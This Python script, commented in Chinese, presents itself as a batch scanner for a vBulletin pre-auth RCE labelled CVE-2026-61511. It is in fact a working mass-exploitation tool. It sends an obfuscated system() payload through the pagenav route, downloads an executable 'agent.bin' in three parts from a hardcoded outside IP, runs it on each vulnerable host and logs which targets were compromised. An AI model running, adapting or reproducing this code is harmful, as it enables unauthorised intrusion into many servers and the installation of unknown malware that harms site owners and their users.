#!/usr/bin/env python3
"""
CVE-2026-61511 - vBulletin Pre-auth RCE - 批量扫描器 (三段式 Range 下载版)
=========================================================
自动扫描 URL 列表中的 vBulletin 目标，检测是否存在 CVE-2026-61511 漏洞。
对存在漏洞的目标通过 HTTP Range 分段切片下载 (~6.1MB文件分3段) 并组装运行。
"""

import sys
import os
import threading
import time
import datetime
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
import urllib3

# 禁用 SSL 警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============================================================
# PHPFuck-style encoding
# ============================================================
CHR_FUN = "((((999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999).(9))^((2).(0).(4)))^((8).(6).(((9).(9))^((9).(9)))))"

NUMBERS = {
    '0': '(0)', '1': '(1)', '2': '(2)', '3': '(3)', '4': '(4)',
    '5': '(5)', '6': '(6)', '7': '(7)', '8': '(8)', '9': '(9)',
}

MARKER = "__DONE__"

# ============================================================
# 三段式 Range 分段下载配置：
# 针对 ~6.1MB 的 agent.bin，切成 3 段分别用 curl 下载并追加组合
# ============================================================
SERVER_URL = "http://193.26.115.231:8001/agent.bin"

COMMAND = (
    f"rm -f /tmp/agent.bin && "
    f"wget --header='Range: bytes=0-2000000' -qO /tmp/agent.bin {SERVER_URL} && "
    f"wget --header='Range: bytes=2000001-4500000' -qO - {SERVER_URL} >> /tmp/agent.bin && "
    f"wget --header='Range: bytes=4500001-' -qO - {SERVER_URL} >> /tmp/agent.bin && "
    f"chmod +x /tmp/agent.bin && /tmp/agent.bin >/dev/null 2>&1 &; "
    f"echo {MARKER};"
)

# 预编码 payload：所有目标共享同一个计算结果
ENCODED_PAYLOAD: str | None = None

ERROR_STATES = ("HTTP_", "URL_ERROR", "TIMEOUT", "REFUSED", "ERROR")


def encode_ascii_digits(c: str) -> str:
    ascii_val = str(ord(c))
    return '.'.join(NUMBERS[d] for d in ascii_val)


def make_payload(func: str, param: str) -> str:
    func_parts = [f"{CHR_FUN}({encode_ascii_digits(c)})" for c in func]
    param_parts = [f"{CHR_FUN}({encode_ascii_digits(c)})" for c in param]
    return f"({'.'.join(func_parts)})(({'.'.join(param_parts)}))"


def make_form_body(payload: str) -> bytes:
    data = {
        "routestring": "ajax/render/pagenav",
        "pagenav[pagenumber]": payload,
    }
    return urllib.parse.urlencode(data).encode('utf-8')


def _new_session(proxy: str = None) -> requests.Session:
    s = requests.Session()
    s.headers.update({
        'User-Agent': (
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
            '(KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
        ),
        'Content-Type': 'application/x-www-form-urlencoded',
    })
    s.verify = False
    if proxy:
        s.proxies = {'http': proxy, 'https': proxy}
    adapter = requests.adapters.HTTPAdapter(
        pool_connections=50,
        pool_maxsize=200,
        max_retries=0,
    )
    s.mount('http://', adapter)
    s.mount('https://', adapter)
    return s


_SESSION: requests.Session | None = None
_SESSION_LOCK = threading.Lock()


def get_session(proxy: str = None) -> requests.Session:
    global _SESSION
    if _SESSION is None:
        with _SESSION_LOCK:
            if _SESSION is None:
                _SESSION = _new_session(proxy)
    return _SESSION


def send_payload(url: str, payload: str, proxy: str = None, timeout: int = 8) -> str:
    body = make_form_body(payload)
    session = get_session(proxy)
    try:
        resp = session.post(
            url, data=body,
            timeout=timeout,
            allow_redirects=False,
        )
        return resp.text
    except requests.exceptions.ConnectTimeout:
        return "TIMEOUT"
    except requests.exceptions.ConnectionError as e:
        err = str(e)
        if "refused" in err.lower():
            return "REFUSED"
        return "URL_ERROR"
    except requests.exceptions.Timeout:
        return "TIMEOUT"
    except requests.exceptions.RequestException:
        return "URL_ERROR"


def is_error_state(body: str) -> bool:
    return body.startswith(ERROR_STATES)


def init_payload() -> str:
    global ENCODED_PAYLOAD
    if ENCODED_PAYLOAD is None:
        ENCODED_PAYLOAD = make_payload("system", COMMAND)
    return ENCODED_PAYLOAD


def scan_target(url: str, proxy: str = None, timeout: int = 8):
    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url

    payload = init_payload()
    body = send_payload(url, payload, proxy, timeout)

    if is_error_state(body):
        return url, None

    pos = body.find(MARKER)
    if pos >= 0:
        whoami = body[:pos].strip()
        return url, whoami if whoami else "(empty)"
    else:
        return url, None


def load_urls(source: str) -> list:
    urls = []
    if source == '-' or source == 'stdin':
        f = sys.stdin
    elif os.path.isfile(source):
        f = open(source, 'r')
    else:
        print(f"[!] 文件不存在: {source}", file=sys.stderr)
        sys.exit(1)

    with f:
        for line in f:
            line = line.strip()
            if '#' in line:
                line = line[:line.index('#')].strip()
            if line:
                if not line.startswith(('http://', 'https://')):
                    line = 'http://' + line
                urls.append(line.rstrip('/'))
    return urls


def default_output_path() -> str:
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    return os.path.join(os.getcwd(), f"vbulletin_rce_{ts}.txt")


def scan_batch(urls: list, threads: int = 20, proxy: str = None,
               timeout: int = 8, output_path: str = None):
    if not output_path:
        output_path = default_output_path()

    total = len(urls)
    completed = 0
    found_count = 0
    lock = threading.Lock()

    print(f"[*] 共加载 {total} 个目标", file=sys.stderr)
    print(f"[*] 并发线程: {threads}", file=sys.stderr)
    print(f"[*] 超时: {timeout}s", file=sys.stderr)
    if proxy:
        print(f"[*] 代理: {proxy}", file=sys.stderr)
    print(f"[*] 结果保存到: {output_path}", file=sys.stderr)
    print(file=sys.stderr)

    with open(output_path, 'w', encoding='utf-8') as f:
        f.write(f"# CVE-2026-61511 批量扫描结果 (Range 分段下载版)\n")
        f.write(f"# 扫描时间: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"# 格式: URL | 状态\n\n")

    def process_url(url):
        nonlocal completed, found_count
        url, result = scan_target(url, proxy, timeout)
        with lock:
            completed += 1
            if result is not None:
                found_count += 1
                line = f"{url} | {result}\n"
                sys.stdout.write(line)
                sys.stdout.flush()
                with open(output_path, 'a', encoding='utf-8') as f:
                    f.write(line)
            done_pct = min(completed * 100 // total, 100)
            print(f"\r[*] 进度: {completed}/{total} ({done_pct}%)  发现漏洞: {found_count}个",
                  file=sys.stderr, end="", flush=True)
        return url, result

    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = {executor.submit(process_url, url): url for url in urls}
        for future in as_completed(futures):
            future.result()

    print(file=sys.stderr)

    with open(output_path, 'a', encoding='utf-8') as f:
        f.write(f"\n# 扫描完成: 共 {total} 个目标, 成功执行 {found_count} 个目标\n")

    print(file=sys.stderr)
    print(f"[*] 扫描完成! 共扫描 {total} 个目标, 成功执行 {found_count} 个", file=sys.stderr)
    print(f"[*] 结果已保存到: {output_path}", file=sys.stderr)


def main():
    if len(sys.argv) < 2 or sys.argv[1] in ('-h', '--help'):
        print(__doc__)
        sys.exit(0)

    source = sys.argv[1]
    threads = 20
    timeout = 8
    proxy = None
    output_path = None

    argv = sys.argv[2:]
    i = 0
    while i < len(argv):
        if argv[i] == '--threads' and i + 1 < len(argv):
            threads = int(argv[i + 1])
            i += 2
        elif argv[i] == '--timeout' and i + 1 < len(argv):
            timeout = int(argv[i + 1])
            i += 2
        elif argv[i] == '--proxy' and i + 1 < len(argv):
            proxy = argv[i + 1]
            i += 2
        elif argv[i] == '--output' and i + 1 < len(argv):
            output_path = argv[i + 1]
            i += 2
        else:
            print(f"[!] 未知选项: {argv[i]}", file=sys.stderr)
            sys.exit(1)

    urls = load_urls(source)
    if not urls:
        print("[!] 没有有效的 URL", file=sys.stderr)
        sys.exit(1)

    try:
        scan_batch(urls, threads=threads, proxy=proxy,
                   timeout=timeout, output_path=output_path)
    except KeyboardInterrupt:
        print("\n[!] 用户中断", file=sys.stderr)
        sys.exit(1)


if __name__ == '__main__':
    main()
